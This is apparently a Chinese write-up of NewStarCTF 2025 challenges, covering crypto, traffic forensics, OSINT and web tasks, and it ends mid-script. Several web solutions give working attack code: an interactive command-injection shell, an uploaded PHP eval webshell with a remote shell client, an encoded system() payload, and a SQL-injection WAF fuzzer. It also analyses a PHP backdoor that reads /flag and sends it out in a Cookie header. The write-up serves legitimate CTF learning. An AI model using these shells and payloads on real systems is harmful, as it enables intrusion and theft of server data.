**计算步骤：**

1. 从 `hint` 列表中取出 `hint[0]` 和 `hint[1]`
2. 计算 `a * hint[0]`
3. 从 `hint[1]` 中减去上一步的结果
4. 将最终结果对 `p` 取模，得到 `message_int`

python

```python
1from Crypto.Util.number import long_to_bytes
2
3a = ...
4p = ...
5hint = ...
6
7# 1. 从 hint 列表中取出前两个元素
8h0 = hint[0]
9h1 = hint[1]
10
11# 2. 根据公式 message_int = (hint[1] - a * hint[0]) mod p 求解
12# Python 的 % 运算符能正确处理负数取模，所以可以直接计算
13message_int = (h1 - a * h0) % p
14print(f"[*] 成功恢复 message_int: m = {message_int}")
15
16flag_bytes = long_to_bytes(message_int)
17flag = flag_bytes.decode('utf-8')
18print(flag)
```

text

```
1[*] 成功恢复 message_int: m = 56006392793428429658174402239819000060300656649754549632005403493317815055195551066672537705480730237
2flag{c3bc3ead-01e3-491b-aa2d-d2f042449fd6}
```

#### FLAG

flag

```
🚩flag{c3bc3ead-01e3-491b-aa2d-d2f042449fd6}
```

### Sagemath使用指哪？

#### Challenge

> 使用Sagemath运行程序以获得flag
>
> 【难度：简单】

python

```python
1# Sage 9.3
2
3key=1
4G = PSL(2, 11)
5key*=G.order()
6G = CyclicPermutationGroup(11)
7key*=G.order()
8G = AlternatingGroup(114)
9key*=G.order()
10G = PSL(4, 7)
11key*=G.order()
12G = PSU(3, 4)
13key*=G.order()
14G = MathieuGroup(12)
15key*=G.order()
16
17c=91550542840025722520458836108112308924742424464072171170891749838108012046397534151231852770095499011
18
19key=(int(str(bin(key))[2:][0:42*8],2))
20m=c^^key
21f=[]
22while m>0:
23    x=m%256
24    f.append(chr(x))
25    m//=256
26f.reverse()
27flag="".join(i for i in f )
28print(flag)
```

#### Solution

直接用 sage 运行就行

cmd

```cmd
1(sage) ┌──(kali㉿kali)-[~/Desktop]
2└─$ sage sagematch.sage
3flag{e142d08c-7e7d-43ed-b5ad-af51ffc512ee}
```

#### FLAG

flag

```
🚩flag{e142d08c-7e7d-43ed-b5ad-af51ffc512ee}
```

# Week 2

## Misc

### 星期四的狂想

#### Challenge

> 怎么又是星期四，一到星期四群里就出现了各种稀奇古怪的星期四文案。最近 null 的服务器被人植入了星期四文案，让 null 甚是苦恼。好在他把流量截取下来了，你来帮他看看吧。
>
> 【难度：困难】

#### Solution

攻击链条分析：

1. **文件准备：** 攻击者先后上传了 chickenvivo50.php (函数库), crazy.php (读取、混淆flag), index.php (攻击入口和触发器)。
2. **触发攻击 (Frame 519)：** 攻击者向 `/uploads/?cmd=ThURSDAY` 发起了一个 POST 请求。
   - URL参数：cmd=ThURSDAY
   - POST内容：file=crazy.php
3. **后门执行逻辑：**
   - 服务器执行 `index.php`
   - `index.php` 包含了 `chickenvivo50.php`
   - `index.php` 通过 `require_once($_POST["file"])` 包含了 `crazy.php`
   - `crazy.php` 执行后读取服务器根目录下的 `/flag` 文件，对其内容进行混淆（随机反转或ROT13加密），然后存入一个全局变量 `$GLOBALS['ThURSDAY']`
   - `index.php` 接着执行 `code($_GLOBALS[$_GET['cmd']])`，即 `code($GLOBALS['ThURSDAY'])`
   - `code()` 函数将混淆后的 flag 进行 Base64 编码，并构造成一个 HTTP Cookie 头
   - 最后 `getFunction("vivo")` (映射到 header 函数) 将这个构造好的 Cookie 头发送出去
4. **数据窃取 (Frame 521)：** 服务器返回的响应中包含了一个关键的HTTP头 `Cookie: token=R2FYdDNaaHhtWlMwS21TR0szRVZxSUF4QVV5c0hLVzlWZXN0MllwVmdDOUJUTlBaVlM9PQ==`，这串Base64编码的字符串 `R2FYdDNaaHhtWlMwS21TR0szRVZxSUF4QVV5c0hLVzlWZXN0MllwVmdDOUJUTlBaVlM9PQ==` 就是被盗走的数据

分析攻击者上传的 crazy.php 文件（例如在 **Frame 224** 或 **Frame 451** 中）的核心混淆逻辑：

php

```php
1// 1. 读取flag并进行Base64编码
2$flag = base64_encode(file_get_contents("/flag"));
3
4// 2. 初始化一个空字符串
5$hahahahahaha = '';
6
7// 3. 将Base64编码后的flag每10个字符分割成一个块
8foreach (str_split($flag, 10) as $part) {
9    // 4. 对每个块进行随机操作：要么字符串反转，要么ROT13加密
10    if (rand(0, 1)) {
11        $part = strrev($part); // 字符串反转
12    } else {
13        $part = str_rot13($part); // ROT13
14    }
15    // 5. 将处理后的块拼接起来
16    $hahahahahaha .= $part;
17}
18// 6. 将最终拼接的字符串再进行一次Base64编码，放入Cookie
19// (这个逻辑在index.php中通过调用crazy.php里的code()函数实现)
```

对 Cookie 中的 token 值 `R2FYdDNaaHhtWlMwS21TR0szRVZxSUF4QVV5c0hLVzlWZXN0MllwVmdDOUJUTlBaVlM9PQ==` 进行 Base64解码得到：`GaXt3ZhxmZS0KmSGK3EVqIAxAUysHKW9Vest2YpVgC9BTNPZVS==`

脚本爆破

python

```python
1import base64
2import re
3from itertools import product
4
5def rot13(s: str) -> str:
6    """
7    对字符串进行ROT13操作
8    """
9    result = ""
10    for char in s:
11        if 'a' <= char <= 'z':
12            result += chr((ord(char) - ord('a') + 13) % 26 + ord('a'))
13        elif 'A' <= char <= 'Z':
14            result += chr((ord(char) - ord('A') + 13) % 26 + ord('A'))
15        else:
16            result += char
17    return result
18
19def is_valid_base64_chunk(s: str) -> bool:
20    """
21    检查字符串块是否只包含有效的Base64内容字符 (A-Z, a-z, 0-9, +, /)
22    """
23    return re.match(r'^[A-Za-z0-9+/]*$', s) is not None
24
25# 1. 输入 $hahahahahaha
26encoded_str = "GaXt3ZhxmZS0KmSGK3EVqIAxAUysHKW9Vest2YpVgC9BTNPZVS=="
27
28# 2. 自动分块
29chunks = [encoded_str[i:i+10] for i in range(0, len(encoded_str), 10)]
30print(f"[*] Input string split into {len(chunks)} chunks:")
31print(chunks)
32print("-" * 30)
33
34# 3. 分析每个块的可能性
35all_possibilities = []
36for i, chunk in enumerate(chunks):
37    if "=" in chunk:
38        all_possibilities.append([chunk])
39        continue
40
41    chunk_possibilities = []
42
43    # 可能性1: strrev
44    rev_strrev = chunk[::-1]
45    if is_valid_base64_chunk(rev_strrev):
46        chunk_possibilities.append(rev_strrev)
47
48    # 可能性2: rot13
49    rev_rot13 = rot13(chunk)
50    if is_valid_base64_chunk(rev_rot13):
51        chunk_possibilities.append(rev_rot13)
52
53    print(f"[*] Chunk {i+1}: '{chunk}' -> Found {len(chunk_possibilities)} possible reversals: {chunk_possibilities}")
54    all_possibilities.append(chunk_possibilities)
55
56print("-" * 30)
57
58# 4. 爆破所有组合并分析
59found_flags = []
60
61total_combinations = len(list(product(*all_possibilities)))
62print(f"[*] Total combinations to test: {total_combinations}")
63
64for combination in product(*all_possibilities):
65    candidate_b64 = "".join(combination)
66
67    # 5. 尝试解码并验证格式
68    try:
69        decoded_bytes = base64.b64decode(candidate_b64)
70        decoded_text = decoded_bytes.decode('utf-8')
71
72        if decoded_text.startswith('flag{'):
73            print(f"[+] SUCCESS: Found potential flag!")
74            print(f"    - Reassembled B64: {candidate_b64}")
75            print(f"    - Decoded Flag: {decoded_text}")
76            found_flags.append(decoded_text)
77
78    except (UnicodeDecodeError):
79        pass
80
81if not found_flags:
82    print("[-] FAILED: No combination resulted in a valid flag format.")
```

#### FLAG

flag

```
🚩flag{What_1S_tHuSd4y_Quickly_VIVO50}
```

### MISC城邦-NewKeyboard

#### Challenge

> 欢迎挑战者们来到第二周的Misc考核，本关由手持keyboard的侍卫看守能量核心，请挑战者们通过分析侍卫发出的流量获取最终的flag吧！
>
> 【难度：中等】

#### Solution

我们得到两个`.pcapng`流量包文件：

1. `abcdefghijklmnopqrstuvwxyz1234567890-_!{}.pcapng`：文件名本身告诉了我们流量中按键的顺序，我们可以用它来建立 USB 数据和实际字符之间的映射关系
2. `newkeyboard.pcapng`：这是目标文件，里面包含了未知的键盘输入

显然本题的任务是利用 `abcdefghijklmnopqrstuvwxyz1234567890-_!{}.pcapng` 建立映射表，然后根据此提取出 `newkeyboard.pcapng` 的输入

用 tshark 从两个 pcapng 文件中提取出 `usbhid.data` 字段的内容：

cmd

```cmd
1tshark -r abcdefghijklmnopqrstuvwxyz1234567890-_!{}.pcapng -Y "usbhid.data" -T fields -e usbhid.data > raw_keymap_data.txt
2tshark -r newkeyboard.pcapng -Y "usbhid.data" -T fields -e usbhid.data > raw_target_data.txt
```

打开 `raw_keymap_data.txt` 进行分析，这些数据是没有分隔符的长字符串：

text

```
10100100000000000...  // 'a' 按下
20100000000000000...  // 按键释放
30100200000000000...  // 'b' 按下
40100000000000000...  // 按键释放
5...
60102000000000020...  // '_' (Shift + -) 按下
7...
```

通过观察，我们可以得出结论：

- 数据是成对出现的“按下”和“释放”
- “释放”事件的数据固定为 `0100000000000000...`
- 按键信息似乎是一种位掩码 ，存储在数据的特定位置
- 带有 `Shift` 的按键，其数据前缀会从 `0100` 变为 `0102`

深入分析 `raw_keymap_data.txt` 后发现在输入需要按 `Shift` 的特殊字符时会产生一些额外的中间状态数据包，例如：

1. 按下 `Shift` 和 `-` (产生 `_` 的数据)
2. 释放 `-` 时 `Shift` 键可能还按着，产生了一个只有 `Shift` 状态的数据包
3. 释放 `Shift`

手动清洗数据（只保留按下的，把释放按键的给删了，把脏数据给清除了）得到：

text

```
101001000000000000000000000000000000000000000
201002000000000000000000000000000000000000000
301004000000000000000000000000000000000000000
401008000000000000000000000000000000000000000
501000001000000000000000000000000000000000000
601000002000000000000000000000000000000000000
701000004000000000000000000000000000000000000
801000008000000000000000000000000000000000000
901000010000000000000000000000000000000000000
1001000020000000000000000000000000000000000000
1101000040000000000000000000000000000000000000
1201000080000000000000000000000000000000000000
1301000000010000000000000000000000000000000000
1401000000020000000000000000000000000000000000
1501000000040000000000000000000000000000000000
1601000000080000000000000000000000000000000000
1701000000100000000000000000000000000000000000
1801000000200000000000000000000000000000000000
1901000000400000000000000000000000000000000000
2001000000800000000000000000000000000000000000
2101000000000100000000000000000000000000000000
2201000000000200000000000000000000000000000000
2301000000000400000000000000000000000000000000
2401000000000800000000000000000000000000000000
2501000000001000000000000000000000000000000000
2601000000002000000000000000000000000000000000
2701000000004000000000000000000000000000000000
2801000000008000000000000000000000000000000000
2901000000000001000000000000000000000000000000
3001000000000002000000000000000000000000000000
3101000000000004000000000000000000000000000000
3201000000000008000000000000000000000000000000
3301000000000010000000000000000000000000000000
3401000000000020000000000000000000000000000000
3501000000000040000000000000000000000000000000
3601000000000080000000000000000000000000000000
3701000000000000200000000000000000000000000000
3801020000000000200000000000000000000000000000
3901020000004000000000000000000000000000000000
4001020000000000800000000000000000000000000000
4101020000000000000100000000000000000000000000
```

再用脚本映射数据即可

python

```python
1known_chars = "abcdefghijklmnopqrstuvwxyz1234567890-_!{}"
2
3keymap_file = "raw_keymap_data.txt"
4target_file = "raw_target_data.txt"
5
6data_to_char_map = {}
7with open(keymap_file, 'r', encoding='utf-8') as f:
8    keymap_lines = [line.strip() for line in f if line.strip()]
9
10data_to_char_map = dict(zip(keymap_lines, known_chars))
11
12flag = ""
13
14with open(target_file, 'r', encoding='utf-8') as f:
15    target_lines = [line.strip() for line in f if line.strip()]
16
17for line in target_lines:
18    char = data_to_char_map.get(line)
19    if char:
20        flag += char
21
22print(flag)
```

#### FLAG

flag

```
🚩flag{th1s_is_newkeyboard_y0u_get_it!}
```

### 美妙的音乐

#### Challenge

> 小明最近发现了一首好听的曲子，他把曲子发给你并邀请你一起欣赏，可是这个曲子似乎有什么不对劲的地方？
>
> 【难度：简单】

#### Solution

找个在线网站打开这个 midi 文件即可 <https://signalmidi.app/>

![NewStarCTF2025-7](./images/08.webp)

好听~

#### FLAG

flag

```
🚩flag{thi5_1S_m1Di_5tEG0}
```

### OSINT-威胁情报

#### Challenge

> 城邦受到了未知APT组织的攻击，目前已解除威胁，但留下了恶意文件的hash值。为了以后的安全，请Newstar们进行调查，帮助城邦们完善威胁情报吧！flag格式：flag{apt组织名称_通信C2服务器域名_恶意文件编译时间(年-月-日)}；所有字母全部小写
>
> 【难度：简单】

text

```
1hash:2c796053053a571e9f913fd5bae3bb45e27a9f510eace944af4b331e802a4ba0
```

#### Solution

在 [微步在线云沙箱](https://s.threatbook.com/report/file/2c796053053a571e9f913fd5bae3bb45e27a9f510eace944af4b331e802a4ba0) 可以找到所有答案（在 [ANY.RUN - Malware Sandbox Online](https://any.run/report/2c796053053a571e9f913fd5bae3bb45e27a9f510eace944af4b331e802a4ba0/42b56959-7f3e-46b8-b286-3f5765a5d67b) 也是）

#### FLAG

flag

```
🚩flag{kimsuky_alps.travelmountain.ml_2021-03-31}
```

### 日志分析-不敬者的闯入

#### Challenge

> 在抗日战争暨世界反法西斯战争胜利80周年
>
> 前夕，城邦的临时工搭建了一个纪念网站，帮助人们恢复记忆。一些不法分子妄图破坏新世界的记忆，企图摧毁网站，幸好临时工及时止损关闭了该网站的服务，才保住了历史的记忆。请挑战者们通过保留的网站日志，帮助临时工找到不敬者的木马威胁，让临时工能保住这份来之不易的工作吧！
>
> 【难度：简单】

#### Solution

搜索 `shell` 找到好几条类似这样的数据

text

```
1171.16.20.55 - - [30/Aug/2025:18:28:22 +0800] "GET /admin/Webshell HTTP/1.1" 200 63
```

（已经把 webshell 写脸上了

访问 `/admin/Webshell` 就能拿到 flag

text

```
1<?php eavl($_POST['flag{e4f8406a-0cd4-4483-b288-221b5941ad65}'])?>
```

#### FLAG

flag

```
🚩flag{e4f8406a-0cd4-4483-b288-221b5941ad65}
```

## Web

### DD加速器

#### Challenge

> D师傅在服务器上部署了一个加速器，并且提供一个页面来ping游戏服务器…
>
> 【难度：简单】

#### Solution

有命令注入漏洞，例如输入 `;id` 就会返回 `uid=33(www-data) gid=33(www-data) groups=33(www-data)`

读取根目录的 `flag` 文件发现是 fake flag，然后注意到根目录下面有一个隐藏文件夹（名字是随机生成的），它的名字还很长

这说明后端对 target 参数的长度做了限制，因此将一个长命令分拆成多个短命令，在 `/tmp` 逐步构建一个脚本文件，最后再执行这个脚本

python

```python
1import requests
2from bs4 import BeautifulSoup
3
4# 目标 URL
5URL = ...
6
7# 创建一个会话以保持连接
8session = requests.Session()
9
10def execute_command(command):
11    """
12    发送带有注入命令的POST请求，并返回执行结果。
13    """
14    # 构造注入 payload。分号(;)用于分隔前一个无效命令和我们想要执行的命令。
15    payload = {
16        'region': 'cn',
17        'target': f'; {command}'
18    }
19
20    try:
21        # 发送 POST 请求
22        response = session.post(URL, data=payload)
23        response.raise_for_status()  # 如果请求失败（如404, 500），则抛出异常
24
25        # 使用 BeautifulSoup 解析返回的 HTML
26        soup = BeautifulSoup(response.text, 'html.parser')
27
28        # 找到包含结果的 <pre> 标签
29        result_tag = soup.find('pre')
30
31        if result_tag:
32            # 返回标签内的文本内容，并去除首尾空白
33            return result_tag.get_text().strip()
34        else:
35            return "[-] Error: Could not find the result tag in the response."
36
37    except requests.exceptions.RequestException as e:
38        return f"[-] An error occurred: {e}"
39
40def main():
41    print("Target:", URL)
42    print("Type 'exit' or 'quit' to close the shell.")
43    print("-" * 45)
44
45    while True:
46        try:
47            # 获取用户输入的命令
48            cmd = input("shell> ")
49
50            # 检查退出条件
51            if cmd.lower() in ["exit", "quit"]:
52                print("Exiting.")
53                break
54
55            # 如果输入为空，则继续下一次循环
56            if not cmd:
57                continue
58
59            # 执行命令并获取结果
60            result = execute_command(cmd)
61
62            # 打印结果
63            print(result)
64
65        except KeyboardInterrupt:
66            print("\nExiting.")
67            break
68        except Exception as e:
69            print(f"An unexpected error occurred: {e}")
70            break
71
72if __name__ == "__main__":
73    main()
74
75
76"""
77echo -n 'find /' >/tmp/q
78echo -n ' -name ' >>/tmp/q
79echo -n '"*fl' >>/tmp/q
80echo -n 'ag*"' >>/tmp/q
81echo -n ' 2>/dev' >>/tmp/q
82echo -n '/null' >>/tmp/q
83cat /tmp/q
84sh /tmp/q
85
86
87echo -n 'cat /.' >/tmp/w
88echo -n '7si30mx' >>/tmp/w
89echo -n '0bii6bl' >>/tmp/w
90echo -n 'qz3d9oi' >>/tmp/w
91echo -n '1vrvfz4' >>/tmp/w
92echo -n '5g3d' >>/tmp/w
93echo -n '/flag' >>/tmp/w
94cat /tmp/w
95sh /tmp/w
96"""
```

cmd

```cmd
1shell> echo -n 'find /' >/tmp/q
2执行失败
3shell> echo -n ' -name ' >>/tmp/q
4执行失败
5shell> echo -n '"*fl' >>/tmp/q
6执行失败
7shell> echo -n 'ag*"' >>/tmp/q
8执行失败
9shell> echo -n ' 2>/dev' >>/tmp/q
10执行失败
11shell> echo -n '/null' >>/tmp/q
12执行失败
13shell> cat /tmp/q
14find / -name "*flag*" 2>/dev/null
15shell> sh /tmp/q
16/usr/include/x86_64-linux-gnu/bits/waitflags.h
17/usr/include/x86_64-linux-gnu/bits/ss_flags.h
18/usr/include/x86_64-linux-gnu/asm/processor-flags.h
19/usr/include/linux/kernel-page-flags.h
20/usr/include/linux/tty_flags.h
21/usr/lib/x86_64-linux-gnu/perl/5.28.1/bits/ss_flags.ph
22/usr/lib/x86_64-linux-gnu/perl/5.28.1/bits/waitflags.ph
23/usr/local/lib/php/build/ax_check_compile_flag.m4
24/usr/share/dpkg/buildflags.mk
25/usr/bin/dpkg-buildflags
26/sys/kernel/mm/prezero/page_clear_engine/hw_flag_cc
27/sys/devices/pnp0/00:04/tty/ttyS0/flags
28/sys/devices/platform/serial8250/tty/ttyS2/flags
29/sys/devices/platform/serial8250/tty/ttyS3/flags
30/sys/devices/platform/serial8250/tty/ttyS1/flags
31/sys/devices/pci0000:00/0000:00:06.0/virtio3/net/eth0/flags
32/sys/devices/virtual/net/lo/flags
33/sys/devices/virtual/net/dummy0/flags
34/sys/module/scsi_mod/parameters/default_dev_flags
35/proc/sys/kernel/acpi_video_flags
36/proc/kpageflags
37/.7si30mx0bii6blqz3d9oi1vrvfz45g3d/flag
38/flag
39shell> echo -n 'cat /.' >/tmp/w
40执行失败
41shell> echo -n '7si30mx' >>/tmp/w
42执行失败
43shell> echo -n '0bii6bl' >>/tmp/w
44执行失败
45shell> echo -n 'qz3d9oi' >>/tmp/w
46执行失败
47shell> echo -n '1vrvfz4' >>/tmp/w
48执行失败
49shell> echo -n '5g3d' >>/tmp/w
50执行失败
51shell> echo -n '/flag' >>/tmp/w
52执行失败
53shell> cat /tmp/w
54cat /.7si30mx0bii6blqz3d9oi1vrvfz45g3d/flag
55shell> sh /tmp/w
56flag{1a737c7c-1146-4fd4-a6d9-0bb447802cb0}
```

#### FLAG

flag

```
🚩flag{1a737c7c-1146-4fd4-a6d9-0bb447802cb0}
```

### 搞点哦润吉吃吃橘

#### Challenge

> Doro把自己最心爱的橘子放在了保险冰箱中，为了一探究竟这橘子有多稀奇，你决定打开这个保险装置，但是遇到一些棘手的问题…
>
> 【难度：简单】

#### Solution

首先在页面原代码找到泄露的账密 `Doro/Doro_nJlPVs_@123`

登进去之后有一个小挑战，手动完成很容易超时，直接在控制台发包解题：

js

```js
1async function solveChallengeInConsole() {
2    try {
3        // 1. 模拟点击"开始验证"获取挑战参数
4        const startResponse = await fetch('/start_challenge', {
5            method: 'POST',
6            headers: { 'Content-Type': 'application/json' }
7        });
8        const challengeData = await startResponse.json();
9
10        // 2. 从返回的数据中解析出计算所需的变量
11        // 使用正则表达式从 expression 字符串中提取时间戳
12        const timestampMatch = challengeData.expression.match(/\((\d+)/);
13        if (!timestampMatch) {
14            console.error("无法解析时间戳");
15            return;
16        }
17
18        // 使用 BigInt 来处理可能超出 JavaScript 安全整数范围的大数计算
19        const timestamp = BigInt(timestampMatch[1]);
20        const multiplier = BigInt(challengeData.multiplier);
21        const xor_value = BigInt(challengeData.xor_value);
22
23        // 3. 根据公式计算 token
24        const token = (timestamp * multiplier) ^ xor_value;
25
26        // 4. 提交计算出的 token 进行验证
27        const verifyResponse = await fetch('/verify_token', {
28            method: 'POST',
29            headers: { 'Content-Type': 'application/json' },
30            // 将 BigInt 转换为普通 Number 类型再发送，因为 JSON 不支持 BigInt
31            body: JSON.stringify({ token: Number(token) })
32        });
33
34        const result = await verifyResponse.json();
35
36        // 5. 显示最终结果
37        if (result.success && result.flag) {
38            console.log(`%c${result.flag}`, "color: red; font-size: 16px; font-weight: bold;");
39        }
40
41    } catch (error) {
42        console.error(error);
43    }
44}
45
46solveChallengeInConsole();
```

#### FLAG

flag

```
🚩flag{5dc03b48-d56b-4225-920b-43fb837b6b39}
```

### 真的是签到诶

#### Challenge

> 到了 week2 的签到题目？？？真的是签到吗？真的是签到吗？真的是签到吗？
>
> 【难度：签到】

#### Solution

给 AI 写了一个交互式的 shell，然后读取根目录的 `flag` 文件就行

python

```python
1import requests
2import base64
3import codecs
4
5url = "https://eci-2ze3zu83b4b1t4z1khnk.cloudeci1.ichunqiu.com:80/"
6
7def atbash(text):
8    """Python implementation of the Atbash cipher."""
9    result = ''
10    for char in text:
11        if 'a' <= char.lower() <= 'z':
12            is_upper = char.isupper()
13            base = ord('A') if is_upper else ord('a')
14            offset = ord(char.lower()) - ord('a')
15            new_char_code = base + (25 - offset)
16            result += chr(new_char_code)
17        else:
18            result += char
19    return result
20
21def create_payload(command):
22    """Encodes a shell command into the final Base64 payload."""
23    command_no_spaces = command.replace(' ', '${IFS}')
24    php_command = f"system('{command_no_spaces}');"
25    payload_after_rot13 = codecs.encode(php_command, 'rot_13')
26    payload_after_atbash = atbash(payload_after_rot13)
27    final_payload = base64.b64encode(payload_after_atbash.encode('utf-8')).decode('utf-8')
28    return final_payload
29
30# --- Main Interactive Loop ---
31print(f"[*] Target URL: {url}")
32print("Type 'exit' or 'quit' to close.")
33
34while True:
35    try:
36        user_command = input("shell > ")
37        if user_command.lower() in ['exit', 'quit']:
38            print("Exiting.")
39            break
40        if not user_command:
41            continue
42
43        encoded_payload = create_payload(user_command)
44        data = {'cipher': encoded_payload}
45
46        response = requests.post(url, data=data, timeout=10)
47
48        response_text = response.text
49
50        # Define the text that comes BEFORE and AFTER our command output
51        start_marker = "</span>\n</code>"
52        end_marker = "真的是签到吗？"
53
54        if start_marker in response_text and end_marker in response_text:
55            # 1. Split the response by the start_marker and take the second part
56            temp_output = response_text.split(start_marker, 1)[1]
57
58            # 2. Split that result by the end_marker and take the first part
59            command_output = temp_output.split(end_marker, 1)[0].strip()
60
61            # 3. Print the clean output
62            if command_output:
63                print(command_output)
64            else:
65                # This handles commands that have no output (like `cd` or an empty `ls`)
66                print("(Command executed with no output)")
67        else:
68            # This block runs if the page structure is unexpected (e.g., environment expired)
69            print("\n[!] Error: Could not find the expected page structure.")
70            print(f"    - HTTP Status Code: {response.status_code}")
71            print("\n    --- Raw Server Response ---")
72            print(response.text)
73            print("    ---------------------------\n")
74
75    except KeyboardInterrupt:
76        print("\nExiting.")
77        break
```

#### FLAG

flag

```
🚩flag{da78849d-533f-462f-a159-774aeb27df56}
```

### 白帽小K的故事（1）

#### Challenge

> 小 K 为了成为最强的 NewStar，在阴差阳错之下来到了索拉里斯大陆，被风暴席卷的她飞到了黑海岸。在那里，泰提斯系统突然发难，漂泊者拜托小 K 解决难题。为了成为最强 NewStar，小 K 毅然接受了挑战！
>
> 【难度：困难】

#### Solution

可以上传文件，猜测是有文件上传漏洞

猜测后端没校验文件类型，直接写一个 Python 脚本发包：

python

```python
1import requests
2import urllib3
3urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
4url = "https://.../v1/upload"
5
6files = {
7    'file': (
8        "shell.php",
9        "<?php @eval($_POST['cmd']);?>",
10        'audio/mpeg'
11    )
12}
13
14response = requests.post(url, files=files, verify=False, timeout=10)
15print(response.text)
16
17# {"success":"File uploaded","file":"shell.php"}
```

然后直接连接 `https://.../v1/music?file=shell.php` 发现连不上，回来看提示说要看源代码

html

```html
1// TODO：
2// 小岸同学到时候记得把这个函数删掉
3async function fetchload(file) {
4    try {
5        const res = await fetch('/v1/onload', {
6            method: 'POST',
7            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
8            body: `file=${encodeURIComponent(file)}`
9        });
10        const data = await res.json();
11        if (data.success) {
12            console.log('File content:', data.success);
13        } else {
14            console.error('Error loading file:', data.error);
15        }
16    } catch (e) {
17        console.error('Request failed', e);
18    }
19}
```

用脚本连上去看看

python

```python
1import requests
2import sys
3import urllib3
4urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
5
6# 目标URL
7url = "https://.../v1/onload"
8
9# webshell文件名
10webshell_filename = "shell.php"
11
12# webshell中接收命令的POST参数名
13POST_PARAMETER_CMD = "cmd"
14
15def run_command(command):
16    """
17    通过 /v1/onload 接口包含并执行webshell里的命令
18    """
19    escaped_command = command.replace("'", "'\\''")
20    php_payload = f"system('{escaped_command}');"
21
22    # 构造POST请求的数据
23    data = {
24        'file': webshell_filename,
25        POST_PARAMETER_CMD: php_payload
26    }
27
28    try:
29        response = requests.post(url, data=data, verify=False, timeout=15)
30
31        if response.status_code == 200:
32            try:
33                json_response = response.json()
34                if 'success' in json_response:
35                    return json_response['success']
36                elif 'error' in json_response:
37                    return f"Server Error: {json_response['error']}"
38                else:
39                    return response.text
40            except requests.exceptions.JSONDecodeError:
41                return response.text
42        else:
43            return f"Error: Server returned status code {response.status_code}\nResponse: {response.text}"
44
45    except requests.exceptions.RequestException as e:
46        return f"Request failed: {e}"
47
48def interactive_shell():
49    """交互式shell"""
50    print(f"[*] Target endpoint: {url}")
51    print("[*] Type 'exit' or 'quit' to close the shell.")
52
53    while True:
54        try:
55            command_to_run = input("shell > ")
56
57            if command_to_run.lower() in ["exit", "quit"]:
58                break
59
60            if not command_to_run:
61                continue
62
63            result = run_command(command_to_run)
64            print(result)
65
66        except KeyboardInterrupt:
67            print("\n[*] Shell closed by user.")
68            break
69        except Exception as e:
70            print(f"An error occurred: {e}")
71            break
72
73    print("[*] Exiting webshell.")
74
75if __name__ == "__main__":
76    interactive_shell()
```

在根目录发现 `flag`

#### FLAG

flag

```
🚩flag{717ef2a9-fbcf-42ab-bd1b-3d246c355992}
```

### 小E的管理系统

#### Challenge

> 小E开发了一个服务器管理系统，能实时监测服务器状态并显示出来。为了防止系统被入侵，小E特地给其中的查询功能上了防火墙，但是即便如此，这个系统依然脆弱不堪，只因为使用了原始的SQL拼接——你能绕过小E的防火墙，拿到数据库里的秘密吗？
>
> 【难度：困难】

#### Solution

**Step 1: 确认注入点**

最初的探测表明，`id` 参数存在可执行运算的特征，这是数字型注入的典型标志。

**证据:**

- **请求 1:** `.../query.php?id=3%7C3` (URL编码的 `3|3`)

  json

  ```json
  1[{id: 3, cpu: "5%", ...}]
  ```

  *分析: `3|3` (按位或) 的结果是 `3`。*
- **请求 2:** `.../query.php?id=3%7C4` (URL编码的 `3|4`)

  json

  ```json
  1[{id: 7, cpu: "78%", ...}]
  ```

  *分析: `3|4` (按位或) 的结果是 `7`。*

**结论:** `id` 参数被直接拼接到 SQL 查询中，存在整数型注入漏洞。

---

**Step 2: WAF 规则探测**

探测哪些字符和语法被禁止

python

```python
1import requests
2import urllib.parse
3import time
4from colorama import init, Fore, Style
5init(autoreset=True)
6
7# --- 配置区 ---
8TARGET_URL_TEMPLATE = "https://.../query.php?id={payload}"
9BLOCKED_STATUS_CODES = {403, 406}
10BLOCKED_KEYWORDS = ["firewall blocked", "forbidden", "waf", "access denied"]
11
12# --- Fuzzing 载荷区 ---
13payloads_to_discover = {
14    "operators": [
15        "|", "&", "^", "~", "+", "-", "*", "/", "%", "<<", ">>"
16    ],
17    "logic_comparisons": [
18        "=", ">", "<", "<>", "!=", "like", "regexp", "is"
19    ],
20    "parentheses": [
21        "(", ")", "()"
22    ],
23    "comments_and_whitespace": [
24        "/**/",          # 内联注释
25        "/*comment*/",   # 带内容的注释
26        "%0a",           # 换行符 \n
27        "%0d",           # 回车符 \r
28        "%09",           # Tab符
29        " ",             # 普通空格 (虽然被fuzz过，但单独再测)
30        "#comment",      # MySQL 注释
31        "-- comment",    # SQL 注释 (注意末尾空格)
32    ],
33    "keyword_bypass_wrappers": [
34        "/*!{word}*/",
35        "/*!50000{word}*/", # MySQL 5.0+ 版本注释
36    ]
37}
38
39def get_response(payload):
40    """封装请求逻辑"""
41    try:
42        encoded_payload = urllib.parse.quote(payload, safe='')
43        url = TARGET_URL_TEMPLATE.format(payload=encoded_payload)
44        # print(f"{Style.DIM}  -> Trying URL: {url}") # 取消注释以调试URL
45        response = requests.get(url, timeout=5)
46        return response
47    except requests.exceptions.RequestException as e:
48        print(f"{Fore.MAGENTA}[!] 网络错误 for payload '{payload}': {e}")
49        return None
50
51def is_blocked(response):
52    """判断是否被WAF拦截"""
53    if not response:
54        return True
55    if response.status_code in BLOCKED_STATUS_CODES:
56        return True
57    content = response.text.lower()
58    for keyword in BLOCKED_KEYWORDS:
59        if keyword in content:
60            return True
61    return False
62
63def run_discovery():
64    """主探测函数"""
65    print(f"{Fore.CYAN}[*] 正在建立响应基线...")
66
67    # 基线1: 正常成功的请求
68    baseline_success = get_response("3")
69    if is_blocked(baseline_success):
70        print(f"{Fore.RED}[!] 请检查URL和网络")
71        return
72    print(f"{Fore.GREEN}[+] 成功基线 (id=3): Status={baseline_success.status_code}, Length={len(baseline_success.text)}")
73
74    # 基线2: 正常失败/无结果的请求
75    baseline_notfound = get_response("999999")
76    print(f"{Fore.GREEN}[+] 未找到基线 (id=999999): Status={baseline_notfound.status_code}, Length={len(baseline_notfound.text)}")
77
78    print(f"\n{Fore.CYAN}[*] 开始进行基础功能探测...")
79
80    for category, items in payloads_to_discover.items():
81        print(f"\n{Fore.YELLOW}--- 正在探测类别: {category} ---")
82        for item in items:
83
84            # 对不同的类别使用不同的测试模板
85            if category == "operators":
86                # 模板: 3<op>4 -> 预期结果会改变 (如3|4=7)
87                test_payload = f"3{item}4"
88            elif category == "keyword_bypass_wrappers":
89                 # 测试包装器能否藏住一个被禁的关键词
